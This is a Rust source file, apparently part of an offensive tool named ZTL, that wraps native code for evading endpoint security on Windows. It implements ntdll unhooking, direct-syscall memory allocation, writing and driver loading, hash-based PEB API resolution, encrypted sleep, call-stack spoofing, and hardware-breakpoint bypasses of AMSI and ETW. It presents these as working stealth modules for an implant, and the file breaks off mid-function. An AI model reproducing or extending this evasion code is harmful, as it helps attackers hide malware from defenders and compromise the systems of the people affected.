#![allow(dead_code, unused_imports, unused_variables, unused_comparisons)]
//! Native C/C++ FFI Module for ZTL
//!
//! This module provides Rust bindings to native C/C++ code for advanced
//! stealth techniques that benefit from low-level access.
//!
//! ## Available Functions
//!
//! - `unhook_ntdll()` - Remove all EDR hooks from ntdll.dll
//! - `unhook_ntdll_from_knowndlls()` - More stealthy unhooking via KnownDlls
//! - `unhook_single_function()` - Unhook a specific NT function
//! - `check_if_hooked()` - Check if a function is hooked
//!
//! ## Usage
//!
//! ```rust,ignore
//! use crate::native;
//!
//! // Unhook all of ntdll
//! if native::unhook_ntdll() {
//!     println!("NTDLL unhooked successfully!");
//! }
//!
//! // Or unhook a specific function
//! native::unhook_function("NtAllocateVirtualMemory");
//! ```

use std::ffi::CString;

// Link to the native library compiled by build.rs
#[cfg(target_os = "windows")]
#[link(name = "ztl_native_v2", kind = "static")]
extern "C" {
    fn unhook_ntdll() -> i32;
    fn unhook_ntdll_from_knowndlls() -> i32;
    fn unhook_single_function(function_name: *const i8) -> i32;
    fn check_if_hooked(function_name: *const i8) -> i32;
    fn get_unhook_status() -> i32;
}

/// Result of unhooking operation
#[derive(Debug, Clone, PartialEq)]
pub enum UnhookResult {
    /// Successfully unhooked
    Success,
    /// Already unhooked (no action needed)
    AlreadyUnhooked,
    /// Failed to read ntdll from disk
    DiskReadFailed,
    /// Failed to get ntdll handle
    HandleFailed,
    /// Failed to find .text section
    SectionNotFound,
    /// Failed to change memory protection
    ProtectionFailed,
    /// KnownDlls open failed
    KnownDllsFailed,
    /// Unknown error
    UnknownError(i32),
    /// Not supported on this platform
    NotSupported,
}

impl std::fmt::Display for UnhookResult {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            UnhookResult::Success => write!(f, "NTDLL unhooked successfully"),
            UnhookResult::AlreadyUnhooked => write!(f, "NTDLL already unhooked"),
            UnhookResult::DiskReadFailed => write!(f, "Failed to read ntdll from disk"),
            UnhookResult::HandleFailed => write!(f, "Failed to get ntdll handle"),
            UnhookResult::SectionNotFound => write!(f, "Could not find .text section"),
            UnhookResult::ProtectionFailed => write!(f, "Failed to change memory protection"),
            UnhookResult::KnownDllsFailed => write!(f, "Failed to open KnownDlls"),
            UnhookResult::UnknownError(code) => write!(f, "Unknown error: {}", code),
            UnhookResult::NotSupported => write!(f, "Not supported on this platform"),
        }
    }
}

/// Convert C return code to UnhookResult
fn code_to_result(code: i32) -> UnhookResult {
    match code {
        1 => UnhookResult::Success,
        0 => UnhookResult::AlreadyUnhooked,
        -1 => UnhookResult::DiskReadFailed,
        -2 => UnhookResult::HandleFailed,
        -3 => UnhookResult::SectionNotFound,
        -4 => UnhookResult::ProtectionFailed,
        -8..=-5 => UnhookResult::KnownDllsFailed,
        other => UnhookResult::UnknownError(other),
    }
}

/// Unhook ntdll.dll by reading a clean copy from disk
///
/// This function:
/// 1. Reads clean ntdll.dll from C:\Windows\System32\
/// 2. Parses PE headers to find .text section
/// 3. Overwrites hooked .text with clean bytes
///
/// # Returns
///
/// - `UnhookResult::Success` - All hooks removed
/// - `UnhookResult::AlreadyUnhooked` - Previously unhooked
/// - `UnhookResult::*` - Various failure reasons
///
/// # Example
///
/// ```rust,ignore
/// use crate::native::ntdll_unhook;
///
/// match ntdll_unhook() {
///     UnhookResult::Success => println!("Unhooked!"),
///     UnhookResult::AlreadyUnhooked => println!("Already clean"),
///     err => println!("Failed: {}", err),
/// }
/// ```
#[cfg(target_os = "windows")]
pub fn ntdll_unhook() -> UnhookResult {
    unsafe {
        let result = unhook_ntdll();
        log::info!("[Native] unhook_ntdll() returned: {}", result);
        code_to_result(result)
    }
}

#[cfg(not(target_os = "windows"))]
pub fn ntdll_unhook() -> UnhookResult {
    UnhookResult::NotSupported
}

/// Unhook ntdll from KnownDlls section (more stealthy)
///
/// Instead of reading from disk, this opens the ntdll section object
/// from \KnownDlls\, which can evade file system monitoring.
///
/// # Returns
///
/// Same as `ntdll_unhook()`
#[cfg(target_os = "windows")]
pub fn ntdll_unhook_knowndlls() -> UnhookResult {
    unsafe {
        let result = unhook_ntdll_from_knowndlls();
        log::info!("[Native] unhook_ntdll_from_knowndlls() returned: {}", result);
        code_to_result(result)
    }
}

#[cfg(not(target_os = "windows"))]
pub fn ntdll_unhook_knowndlls() -> UnhookResult {
    UnhookResult::NotSupported
}

/// Unhook a single NT function
///
/// Useful for targeted unhooking without affecting the entire .text section.
///
/// # Arguments
///
/// * `function_name` - Name of the function (e.g., "NtAllocateVirtualMemory")
///
/// # Returns
///
/// - `true` if successfully unhooked
/// - `false` if failed
#[cfg(target_os = "windows")]
pub fn unhook_function(function_name: &str) -> bool {
    let c_name = match CString::new(function_name) {
        Ok(s) => s,
        Err(_) => return false,
    };
    
    unsafe {
        let result = unhook_single_function(c_name.as_ptr());
        log::debug!("[Native] unhook_single_function({}) returned: {}", function_name, result);
        result == 1
    }
}

#[cfg(not(target_os = "windows"))]
pub fn unhook_function(_function_name: &str) -> bool {
    false
}

/// Check if a specific NT function is hooked
///
/// # Arguments
///
/// * `function_name` - Name of the function to check
///
/// # Returns
///
/// - `Some(true)` if function is hooked
/// - `Some(false)` if function is not hooked
/// - `None` if check failed
#[cfg(target_os = "windows")]
pub fn is_function_hooked(function_name: &str) -> Option<bool> {
    let c_name = match CString::new(function_name) {
        Ok(s) => s,
        Err(_) => return None,
    };
    
    unsafe {
        match check_if_hooked(c_name.as_ptr()) {
            0 => Some(false),
            1 => Some(true),
            _ => None,
        }
    }
}

#[cfg(not(target_os = "windows"))]
pub fn is_function_hooked(_function_name: &str) -> Option<bool> {
    None
}

/// Get current unhook status
///
/// # Returns
///
/// - `1` = Successfully unhooked
/// - `0` = Not yet unhooked
/// - `-1` = Failed
#[cfg(target_os = "windows")]
pub fn get_status() -> i32 {
    unsafe { get_unhook_status() }
}

#[cfg(not(target_os = "windows"))]
pub fn get_status() -> i32 {
    0
}

/// Initialize native stealth modules
///
/// This should be called early in the application startup.
/// It will attempt to unhook ntdll to remove EDR hooks.
///
/// # Returns
///
/// `true` if initialization was successful
pub fn init() -> bool {
    // eprintln! — pre-logger safe (log::* would be silently discarded here)
    eprintln!("[Native] Unhooking NTDLL...");

    #[cfg(target_os = "windows")]
    {
        // Try disk method first — uses kernel32 APIs (CreateFileW/ReadFile)
        // which EDRs rarely hook for blocking. This avoids the chicken-and-egg
        // problem: KnownDlls uses NtOpenSection from the HOOKED ntdll, so any
        // EDR that hooks NtOpenSection blocks the clean copy attempt.
        match ntdll_unhook() {
            UnhookResult::Success => {
                eprintln!("[Native] NTDLL unhooked via disk read");
                return true;
            }
            UnhookResult::AlreadyUnhooked => {
                eprintln!("[Native] NTDLL already unhooked");
                return true;
            }
            err => {
                eprintln!("[Native] Disk method failed: {} — trying KnownDlls", err);
            }
        }

        // Fall back to KnownDlls (works if disk access is restricted
        // but NtOpenSection isn't hooked)
        match ntdll_unhook_knowndlls() {
            UnhookResult::Success => {
                eprintln!("[Native] NTDLL unhooked via KnownDlls");
                true
            }
            UnhookResult::AlreadyUnhooked => {
                eprintln!("[Native] NTDLL already unhooked");
                true
            }
            err => {
                eprintln!("[Native] ERROR: Failed to unhook NTDLL: {}", err);
                false  // Non-fatal: direct syscalls still work
            }
        }
    }

    #[cfg(not(target_os = "windows"))]
    {
        true  // Not applicable on non-Windows
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    
    #[test]
    fn test_unhook_result_display() {
        assert_eq!(format!("{}", UnhookResult::Success), "NTDLL unhooked successfully");
        assert_eq!(format!("{}", UnhookResult::NotSupported), "Not supported on this platform");
    }
    
    #[test]
    fn test_code_to_result() {
        assert_eq!(code_to_result(1), UnhookResult::Success);
        assert_eq!(code_to_result(0), UnhookResult::AlreadyUnhooked);
        assert_eq!(code_to_result(-1), UnhookResult::DiskReadFailed);
        assert_eq!(code_to_result(-999), UnhookResult::UnknownError(-999));
    }
}

// =============================================================================
// DIRECT SYSCALLS (ASM-based)
// =============================================================================
// These functions use pure ASM stubs to execute syscalls directly,
// completely bypassing ntdll.dll even if it's not unhooked.
// =============================================================================

#[cfg(target_os = "windows")]
#[link(name = "ztl_native_v2", kind = "static")]
extern "C" {
    // Direct syscalls initialization
    fn init_direct_syscalls() -> i32;
    fn get_syscall_count() -> i32;
    fn get_ssn(function_name: *const i8) -> u32;
    fn is_direct_syscalls_ready() -> i32;
    
    // Direct syscall wrappers
    fn direct_NtAllocateVirtualMemory(
        process_handle: *mut std::ffi::c_void,
        base_address: *mut *mut std::ffi::c_void,
        zero_bits: usize,
        region_size: *mut usize,
        allocation_type: u32,
        protect: u32,
    ) -> i32;
    
    fn direct_NtProtectVirtualMemory(
        process_handle: *mut std::ffi::c_void,
        base_address: *mut *mut std::ffi::c_void,
        region_size: *mut usize,
        new_protect: u32,
        old_protect: *mut u32,
    ) -> i32;
    
    fn direct_NtWriteVirtualMemory(
        process_handle: *mut std::ffi::c_void,
        base_address: *mut std::ffi::c_void,
        buffer: *const std::ffi::c_void,
        bytes_to_write: usize,
        bytes_written: *mut usize,
    ) -> i32;
    
    fn direct_NtFreeVirtualMemory(
        process_handle: *mut std::ffi::c_void,
        base_address: *mut *mut std::ffi::c_void,
        region_size: *mut usize,
        free_type: u32,
    ) -> i32;
    
    fn direct_NtClose(handle: *mut std::ffi::c_void) -> i32;

    /// NtLoadDriver — loads a kernel driver via NT registry path.
    /// arg: pointer to UNICODE_STRING containing \Registry\Machine\...\Services\<name>
    fn direct_NtLoadDriver(driver_service_name: *const std::ffi::c_void) -> i32;

    /// NtUnloadDriver — unloads a kernel driver.
    /// Same argument as NtLoadDriver.
    fn direct_NtUnloadDriver(driver_service_name: *const std::ffi::c_void) -> i32;
}

// =============================================================================
// PEB RESOLVER (Module 5 — Import-free API resolution)
// =============================================================================

#[cfg(target_os = "windows")]
#[link(name = "ztl_native_v2", kind = "static")]
extern "C" {
    fn peb_resolver_init() -> i32;
    fn peb_resolver_is_ready() -> i32;
    fn peb_resolve_api(dll_hash: u32, func_hash: u32) -> *mut std::ffi::c_void;
    fn peb_resolve_ntdll(func_hash: u32) -> *mut std::ffi::c_void;
    fn peb_resolve_kernel32(func_hash: u32) -> *mut std::ffi::c_void;
    fn peb_resolve_any(func_hash: u32) -> *mut std::ffi::c_void;
    fn peb_hash_ascii(s: *const i8) -> u32;
}

/// PEB Resolver — import-free API resolution via PEB walk
///
/// Resolves APIs by ROR-13 hash instead of name strings.
/// Eliminates GetProcAddress from import table entirely.
pub mod peb_resolver {
    use super::*;
    use std::ffi::CString;

    /// Pre-computed DLL hashes (Unicode ROR-13, matches peb_resolver.h)
    pub const H_NTDLL: u32    = 0xCEF6E822;
    pub const H_KERNEL32: u32 = 0x8FECD63F;
    pub const H_ADVAPI32: u32 = 0x42CCF79F;

    /// Pre-computed function hashes (ASCII ROR-13, matches peb_resolver.h)
    pub const H_NT_ALLOCATE_VIRTUAL_MEMORY: u32  = 0xD33BCABD;
    pub const H_NT_PROTECT_VIRTUAL_MEMORY: u32   = 0x8C394D89;
    pub const H_NT_FREE_VIRTUAL_MEMORY: u32      = 0xDB63B5AB;
    pub const H_NT_WRITE_VIRTUAL_MEMORY: u32     = 0xC5108CC2;
    pub const H_NT_CREATE_THREAD_EX: u32         = 0x4D1DEB74;
    pub const H_NT_CLOSE: u32                    = 0xDCD44C5F;
    pub const H_NT_DELAY_EXECUTION: u32          = 0xD4F11852;
    pub const H_NT_WAIT_FOR_SINGLE_OBJECT: u32   = 0xAE06C1B2;
    pub const H_NT_QUEUE_APC_THREAD: u32         = 0x52E9A746;
    pub const H_VIRTUAL_ALLOC: u32               = 0x91AFCA54;
    pub const H_VIRTUAL_PROTECT: u32             = 0x7946C61B;
    pub const H_LOAD_LIBRARY_A: u32              = 0xEC0E4E8E;
    pub const H_SYSTEM_FUNCTION_032: u32         = 0xA8A18338;

    /// Initialize the PEB resolver (caches ntdll + kernel32 bases)
    pub fn init() -> bool {
        #[cfg(target_os = "windows")]
        unsafe { peb_resolver_init() != 0 }
        #[cfg(not(target_os = "windows"))]
        false
    }

    /// Check if resolver is ready
    pub fn is_ready() -> bool {
        #[cfg(target_os = "windows")]
        unsafe { peb_resolver_is_ready() != 0 }
        #[cfg(not(target_os = "windows"))]
        false
    }

    /// Resolve API by DLL hash + function hash
    pub fn resolve(dll_hash: u32, func_hash: u32) -> Option<*mut std::ffi::c_void> {
        #[cfg(target_os = "windows")]
        unsafe {
            let ptr = peb_resolve_api(dll_hash, func_hash);
            if ptr.is_null() { None } else { Some(ptr) }
        }
        #[cfg(not(target_os = "windows"))]
        { let _ = (dll_hash, func_hash); None }
    }

    /// Resolve from ntdll by function hash
    pub fn resolve_ntdll(func_hash: u32) -> Option<*mut std::ffi::c_void> {
        #[cfg(target_os = "windows")]
        unsafe {
            let ptr = peb_resolve_ntdll(func_hash);
            if ptr.is_null() { None } else { Some(ptr) }
        }
        #[cfg(not(target_os = "windows"))]
        { let _ = func_hash; None }
    }

    /// Resolve from kernel32 by function hash
    pub fn resolve_kernel32(func_hash: u32) -> Option<*mut std::ffi::c_void> {
        #[cfg(target_os = "windows")]
        unsafe {
            let ptr = peb_resolve_kernel32(func_hash);
            if ptr.is_null() { None } else { Some(ptr) }
        }
        #[cfg(not(target_os = "windows"))]
        { let _ = func_hash; None }
    }

    /// Compute ROR-13 hash of a function name at runtime
    pub fn hash_name(name: &str) -> u32 {
        #[cfg(target_os = "windows")]
        {
            if let Ok(cstr) = CString::new(name) {
                unsafe { peb_hash_ascii(cstr.as_ptr()) }
            } else {
                0
            }
        }
        #[cfg(not(target_os = "windows"))]
        { let _ = name; 0 }
    }
}

// =============================================================================
// FOLIAGE SLEEP (Module 4 — APC-based sleep obfuscation)
// =============================================================================

#[cfg(target_os = "windows")]
#[link(name = "ztl_native_v2", kind = "static")]
extern "C" {
    fn foliage_init() -> i32;
    fn foliage_obfuscated_sleep(ms: u32);
    fn foliage_cleanup();
    fn foliage_is_active() -> i32;
}

/// Foliage Sleep — APC-based sleep obfuscation
///
/// Encrypts .text section with RC4 during sleep.
/// Combined with GhostStack for full sleep stealth.
pub mod foliage {
    #[allow(unused_imports)]
    use super::*;

    /// Initialize foliage sleep (locates .text, resolves APIs via PEB walk)
    pub fn init() -> bool {
        #[cfg(target_os = "windows")]
        unsafe { foliage_init() != 0 }
        #[cfg(not(target_os = "windows"))]
        false
    }

    /// Perform obfuscated sleep — encrypts .text, spoofs stack, waits, decrypts
    pub fn sleep(ms: u32) {
        #[cfg(target_os = "windows")]
        unsafe { foliage_obfuscated_sleep(ms); }
        #[cfg(not(target_os = "windows"))]
        { let _ = ms; std::thread::sleep(std::time::Duration::from_millis(ms as u64)); }
    }

    /// Clean up resources
    pub fn cleanup() {
        #[cfg(target_os = "windows")]
        unsafe { foliage_cleanup(); }
    }

    /// Check if foliage is active
    pub fn is_active() -> bool {
        #[cfg(target_os = "windows")]
        unsafe { foliage_is_active() != 0 }
        #[cfg(not(target_os = "windows"))]
        false
    }
}

/// Direct syscalls module
/// 
/// Provides pure ASM-based syscall execution that completely bypasses ntdll.dll
pub mod direct_syscall {
    use super::*;
    use std::ffi::CString;
    
    /// Initialize direct syscalls by resolving SSNs
    /// 
    /// Returns the number of successfully resolved syscalls
    #[cfg(target_os = "windows")]
    pub fn init() -> i32 {
        unsafe {
            let count = init_direct_syscalls();
            log::info!("[DirectSyscall] Initialized {} syscalls via ASM stubs", count);
            count
        }
    }
    
    #[cfg(not(target_os = "windows"))]
    pub fn init() -> i32 {
        0
    }
    
    /// Check if direct syscalls are ready to use
    #[cfg(target_os = "windows")]
    pub fn is_ready() -> bool {
        unsafe { is_direct_syscalls_ready() == 1 }
    }
    
    #[cfg(not(target_os = "windows"))]
    pub fn is_ready() -> bool {
        false
    }
    
    /// Get the syscall number (SSN) for a function
    #[cfg(target_os = "windows")]
    pub fn get_syscall_number(function_name: &str) -> Option<u32> {
        let c_name = CString::new(function_name).ok()?;
        unsafe {
            let ssn = get_ssn(c_name.as_ptr());
            if ssn != 0xFFFFFFFF {
                Some(ssn)
            } else {
                None
            }
        }
    }
    
    #[cfg(not(target_os = "windows"))]
    pub fn get_syscall_number(_function_name: &str) -> Option<u32> {
        None
    }
    
    /// Get count of resolved syscalls
    #[cfg(target_os = "windows")]
    pub fn count() -> i32 {
        unsafe { get_syscall_count() }
    }
    
    #[cfg(not(target_os = "windows"))]
    pub fn count() -> i32 {
        0
    }
    
    // Memory allocation constants
    pub const MEM_COMMIT: u32 = 0x1000;
    pub const MEM_RESERVE: u32 = 0x2000;
    pub const MEM_RELEASE: u32 = 0x8000;
    pub const PAGE_READWRITE: u32 = 0x04;
    pub const PAGE_EXECUTE_READWRITE: u32 = 0x40;
    pub const PAGE_EXECUTE_READ: u32 = 0x20;
    
    /// Allocate virtual memory using direct syscall
    #[cfg(target_os = "windows")]
    pub fn allocate_memory(
        process_handle: *mut std::ffi::c_void,
        size: usize,
        protect: u32,
    ) -> Result<*mut std::ffi::c_void, i32> {
        unsafe {
            let mut base_address: *mut std::ffi::c_void = std::ptr::null_mut();
            let mut region_size = size;
            
            let status = direct_NtAllocateVirtualMemory(
                process_handle,
                &mut base_address,
                0,
                &mut region_size,
                MEM_COMMIT | MEM_RESERVE,
                protect,
            );
            
            if status >= 0 {
                Ok(base_address)
            } else {
                Err(status)
            }
        }
    }
    
    #[cfg(not(target_os = "windows"))]
    pub fn allocate_memory(
        _process_handle: *mut std::ffi::c_void,
        _size: usize,
        _protect: u32,
    ) -> Result<*mut std::ffi::c_void, i32> {
        Err(-1)
    }
    
    /// Change memory protection using direct syscall
    #[cfg(target_os = "windows")]
    pub fn protect_memory(
        process_handle: *mut std::ffi::c_void,
        address: *mut std::ffi::c_void,
        size: usize,
        new_protect: u32,
    ) -> Result<u32, i32> {
        unsafe {
            let mut base_address = address;
            let mut region_size = size;
            let mut old_protect: u32 = 0;
            
            let status = direct_NtProtectVirtualMemory(
                process_handle,
                &mut base_address,
                &mut region_size,
                new_protect,
                &mut old_protect,
            );
            
            if status >= 0 {
                Ok(old_protect)
            } else {
                Err(status)
            }
        }
    }
    
    #[cfg(not(target_os = "windows"))]
    pub fn protect_memory(
        _process_handle: *mut std::ffi::c_void,
        _address: *mut std::ffi::c_void,
        _size: usize,
        _new_protect: u32,
    ) -> Result<u32, i32> {
        Err(-1)
    }
    
    /// Write to process memory using direct syscall
    #[cfg(target_os = "windows")]
    pub fn write_memory(
        process_handle: *mut std::ffi::c_void,
        address: *mut std::ffi::c_void,
        buffer: &[u8],
    ) -> Result<usize, i32> {
        unsafe {
            let mut bytes_written: usize = 0;
            
            let status = direct_NtWriteVirtualMemory(
                process_handle,
                address,
                buffer.as_ptr() as *const std::ffi::c_void,
                buffer.len(),
                &mut bytes_written,
            );
            
            if status >= 0 {
                Ok(bytes_written)
            } else {
                Err(status)
            }
        }
    }
    
    #[cfg(not(target_os = "windows"))]
    pub fn write_memory(
        _process_handle: *mut std::ffi::c_void,
        _address: *mut std::ffi::c_void,
        _buffer: &[u8],
    ) -> Result<usize, i32> {
        Err(-1)
    }
    
    /// Free virtual memory using direct syscall
    #[cfg(target_os = "windows")]
    pub fn free_memory(
        process_handle: *mut std::ffi::c_void,
        address: *mut std::ffi::c_void,
    ) -> Result<(), i32> {
        unsafe {
            let mut base_address = address;
            let mut region_size: usize = 0;
            
            let status = direct_NtFreeVirtualMemory(
                process_handle,
                &mut base_address,
                &mut region_size,
                MEM_RELEASE,
            );
            
            if status >= 0 {
                Ok(())
            } else {
                Err(status)
            }
        }
    }
    
    #[cfg(not(target_os = "windows"))]
    pub fn free_memory(
        _process_handle: *mut std::ffi::c_void,
        _address: *mut std::ffi::c_void,
    ) -> Result<(), i32> {
        Err(-1)
    }
    
    /// Close a handle using direct syscall
    #[cfg(target_os = "windows")]
    pub fn close_handle(handle: *mut std::ffi::c_void) -> Result<(), i32> {
        unsafe {
            let status = direct_NtClose(handle);
            if status >= 0 {
                Ok(())
            } else {
                Err(status)
            }
        }
    }
    
    #[cfg(not(target_os = "windows"))]
    pub fn close_handle(_handle: *mut std::ffi::c_void) -> Result<(), i32> {
        Err(-1)
    }

    /// Load a kernel driver via NtLoadDriver direct syscall.
    ///
    /// # Arguments
    /// `us` — pointer to a UNICODE_STRING holding the NT registry path:
    ///   `\Registry\Machine\SYSTEM\CurrentControlSet\Services\<name>`
    ///
    /// # Returns
    /// NTSTATUS (0 = STATUS_SUCCESS, negative = error)
    #[cfg(target_os = "windows")]
    pub fn nt_load_driver_direct(us: &winapi::shared::ntdef::UNICODE_STRING) -> i32 {
        // SAFETY: direct_NtLoadDriver expects a UNICODE_STRING-compatible pointer.
        // winapi::shared::ntdef::UNICODE_STRING and UNICODE_STRING_BYOVD in C share
        // the same 3-field layout (Length u16, MaximumLength u16, Buffer *u16).
        unsafe { direct_NtLoadDriver(us as *const _ as *const std::ffi::c_void) }
    }

    #[cfg(not(target_os = "windows"))]
    pub fn nt_load_driver_direct(_us: &std::ffi::c_void) -> i32 { -1 }

    /// Unload a kernel driver via NtUnloadDriver direct syscall.
    #[cfg(target_os = "windows")]
    pub fn zw_unload_driver_direct(us: &winapi::shared::ntdef::UNICODE_STRING) -> i32 {
        unsafe { direct_NtUnloadDriver(us as *const _ as *const std::ffi::c_void) }
    }

    #[cfg(not(target_os = "windows"))]
    pub fn zw_unload_driver_direct(_us: &std::ffi::c_void) -> i32 { -1 }
}


// =============================================================================
// GHOSTSTACK -- Call Stack Spoofing (Module 1)
// =============================================================================
// Replaces the thread's real call stack with synthetic frames pointing to
// ntdll!RtlUserThreadStart -> kernel32!BaseThreadInitThunk before any
// wait/sleep. Makes every sleeping thread look legitimate to EDR stack
// walkers (Process Hacker, ETW StackWalk, Get-InjectedThread).
//
// Architecture: x64 Windows only.
// Implementation: C helper (ghoststack.c) + x64 ASM stubs (ghoststack.S).
// =============================================================================

#[cfg(target_os = "windows")]
#[link(name = "ztl_native_v2", kind = "static")]
extern "C" {
    /// Initialize GhostStack engine -- resolves gadget addresses from
    /// ntdll.dll and kernel32.dll, allocates heap backup buffer.
    /// Returns 0 on success, -1 on failure.
    fn ghost_stack_init() -> i32;

    /// Spoof the call stack before entering a wait/sleep.
    /// Saves real stack to heap, overwrites with synthetic frames.
    /// Returns 0 on success, -1 on failure.
    fn ghost_stack_spoof() -> i32;

    /// Restore the real call stack after waking from wait/sleep.
    /// Copies saved stack data back from heap backup.
    /// Returns 0 on success, -1 on failure.
    fn ghost_stack_restore() -> i32;

    /// Free heap backup buffer and reset all state.
    fn ghost_stack_cleanup();

    /// Check if GhostStack is initialized and ready.
    /// Returns 1 if ready, 0 if not.
    fn ghost_stack_is_ready() -> i32;
}

/// GhostStack call stack spoofing module
///
/// Provides safe Rust wrappers around the native C/ASM GhostStack engine.
/// Use this to make sleeping threads appear legitimate to EDR tools.
///
/// # Usage
///
/// ```rust,ignore
/// use crate::native::ghoststack;
///
/// // Initialize once at startup
/// ghoststack::init();
///
/// // Before sleeping
/// ghoststack::spoof();
/// // ... WaitForSingleObject / NtDelayExecution / sleep ...
/// ghoststack::restore();
///
/// // At shutdown
/// ghoststack::cleanup();
/// ```
pub mod ghoststack {
    /// Initialize the GhostStack engine.
    ///
    /// Resolves gadget addresses from ntdll.dll and kernel32.dll:
    /// - RtlUserThreadStart (thread root frame)
    /// - BaseThreadInitThunk (thread init frame)
    /// - WaitForSingleObjectEx (legitimate sleep frame)
    /// - RET gadget (0xC3 inside ntdll .text section)
    ///
    /// Also allocates a heap buffer for stack backup/restore.
    ///
    /// Must be called once before any spoof/restore calls.
    /// Returns true on success.
    #[cfg(target_os = "windows")]
    pub fn init() -> bool {
        // SAFETY: ghost_stack_init is a C function that:
        // - Calls GetModuleHandleA (safe, no telemetry)
        // - Calls GetProcAddress (safe, standard Win32)
        // - Scans PE .text section for RET gadget (read-only memory scan)
        // - Calls VirtualAlloc for backup buffer (standard allocation)
        // All operations are safe and cannot cause undefined behavior.
        unsafe {
            let result = super::ghost_stack_init();
            if result == 0 {
                log::info!("[GhostStack] Initialized -- gadgets resolved, backup buffer allocated");
                true
            } else {
                log::error!("[GhostStack] Initialization failed (could not resolve gadgets)");
                false
            }
        }
    }

    #[cfg(not(target_os = "windows"))]
    pub fn init() -> bool {
        log::debug!("[GhostStack] Not available on this platform");
        false
    }

    /// Spoof the call stack before entering a wait/sleep.
    ///
    /// This function:
    /// 1. Saves the current RSP, RBP, and return address
    /// 2. Backs up the stack region to a heap buffer
    /// 3. Overwrites the stack with synthetic frames:
    ///    WaitForSingleObjectEx -> BaseThreadInitThunk -> RtlUserThreadStart
    ///
    /// After this call, any stack walker will see a legitimate sleeping thread.
    ///
    /// Returns true on success.
    #[cfg(target_os = "windows")]
    pub fn spoof() -> bool {
        // SAFETY: ghost_stack_spoof reads/writes our own thread's stack.
        // The backup buffer was allocated in init(). Stack writes are to
        // memory we own. The function is not re-entrant (single thread use).
        unsafe {
            let result = super::ghost_stack_spoof();
            if result == 0 {
                log::debug!("[GhostStack] Stack spoofed -- synthetic frames written");
                true
            } else {
                log::warn!("[GhostStack] Spoof failed (not initialized?)");
                false
            }
        }
    }

    #[cfg(not(target_os = "windows"))]
    pub fn spoof() -> bool { false }

    /// Restore the real call stack after waking from wait/sleep.
    ///
    /// Copies the saved stack data from the heap backup back to the
    /// original stack location. Must be called after every spoof()
    /// before the function returns, or the real return address will
    /// be lost and the thread will crash.
    ///
    /// Returns true on success.
    #[cfg(target_os = "windows")]
    pub fn restore() -> bool {
        // SAFETY: ghost_stack_restore copies from our heap backup
        // (allocated in init()) back to the stack address captured
        // by spoof(). Both addresses are valid and owned by us.
        unsafe {
            let result = super::ghost_stack_restore();
            if result == 0 {
                log::debug!("[GhostStack] Stack restored -- real frames recovered");
                true
            } else {
                log::warn!("[GhostStack] Restore failed");
                false
            }
        }
    }

    #[cfg(not(target_os = "windows"))]
    pub fn restore() -> bool { false }

    /// Free the heap backup buffer and reset all state.
    ///
    /// Zeros the backup buffer before freeing to prevent memory forensics
    /// from recovering the real stack contents.
    #[cfg(target_os = "windows")]
    pub fn cleanup() {
        // SAFETY: ghost_stack_cleanup frees our heap buffer via VirtualFree
        // and zeroes the global context. Safe to call multiple times.
        unsafe {
            super::ghost_stack_cleanup();
            log::info!("[GhostStack] Cleaned up -- backup buffer freed");
        }
    }

    #[cfg(not(target_os = "windows"))]
    pub fn cleanup() {}

    /// Check if GhostStack is initialized and ready for use.
    #[cfg(target_os = "windows")]
    pub fn is_ready() -> bool {
        // SAFETY: ghost_stack_is_ready reads a single bool field. No side effects.
        unsafe { super::ghost_stack_is_ready() == 1 }
    }

    #[cfg(not(target_os = "windows"))]
    pub fn is_ready() -> bool { false }
}

// =============================================================================
// HWBP BYPASS -- Patchless AMSI/ETW Bypass (Module 2)
// =============================================================================
// Uses CPU debug registers (DR0-DR3) and a Vectored Exception Handler to
// intercept AmsiScanBuffer and EtwEventWrite WITHOUT patching any memory.
// EDR integrity scanners see clean, untouched DLL bytes.
//
// DR0 = AmsiScanBuffer (AMSI bypass)
// DR1 = EtwEventWrite (ETW bypass)
// DR2 = EtwEventWriteEx (ETW extended bypass)
//
// Implementation: C (hwbp_bypass.c) -- no ASM needed, uses Get/SetThreadContext.
// =============================================================================

#[cfg(target_os = "windows")]
#[link(name = "ztl_native_v2", kind = "static")]
extern "C" {
    /// Install hardware breakpoint bypass for AmsiScanBuffer.
    /// DR0 = AmsiScanBuffer address. VEH returns S_OK + AMSI_RESULT_CLEAN.
    /// Returns 0=success, -1=amsi not loaded, -2=func not found, -3=ctx failed.
    fn hwbp_install_amsi_bypass() -> i32;

    /// Install hardware breakpoint bypass for EtwEventWrite.
    /// DR1 = EtwEventWrite address. VEH returns ERROR_SUCCESS.
    /// Returns 0=success, -1=ntdll not found, -2=func not found, -3=ctx failed.
    fn hwbp_install_etw_bypass() -> i32;

    /// Install hardware breakpoint bypass for EtwEventWriteEx.
    /// DR2 = EtwEventWriteEx address. VEH returns ERROR_SUCCESS.
    /// Returns 0=success, negative=failure.
    fn hwbp_install_etw_ex_bypass() -> i32;

    /// Remove all hardware breakpoints and unregister VEH.
    fn hwbp_remove_all();

    /// Get bypass status bitmask: bit0=AMSI, bit1=ETW, bit2=ETW_Ex.
    fn hwbp_get_status() -> i32;
}

/// Hardware Breakpoint AMSI/ETW bypass module
///
/// Provides patchless bypass of AMSI and ETW using CPU debug registers.
/// Unlike memory patching (which modifies DLL bytes and can be detected by
/// integrity scanners), this approach uses hardware breakpoints that live
/// entirely in CPU registers -- invisible to memory scans.
///
/// # How It Works
///
/// 1. Sets DR0/DR1/DR2 to function entry addresses
/// 2. CPU raises EXCEPTION_SINGLE_STEP when function executes
/// 3. VEH catches exception, sets RAX=0 (success), simulates RET
/// 4. Function "returns success" without executing a single instruction
///
/// # Usage
///
/// ```rust,ignore
/// use crate::native::hwbp_bypass;
///
/// // Install all bypasses at startup
/// hwbp_bypass::install_all();
///
/// // Check status
/// if hwbp_bypass::is_active() {
///     println!("AMSI/ETW bypassed via hardware breakpoints");
/// }
///
/// // Cleanup at shutdown
/// hwbp_bypass::remove_all();
/// ```
pub mod hwbp_bypass {

    /// Install patchless AMSI bypass via hardware breakpoint on DR0.
    ///
    /// Sets DR0 = address of AmsiScanBuffer, configures DR7 for execution breakpoint.
    /// When AmsiScanBuffer is called, VEH intercepts and returns S_OK with AMSI_RESULT_CLEAN.
    ///
    /// Returns true on success, false on failure.
    /// Returns true if AMSI is not loaded (nothing to bypass = success).
    #[cfg(target_os = "windows")]
    pub fn install_amsi() -> bool {
        // SAFETY: hwbp_install_amsi_bypass:
        // - Calls GetModuleHandleA("amsi.dll") -- no telemetry
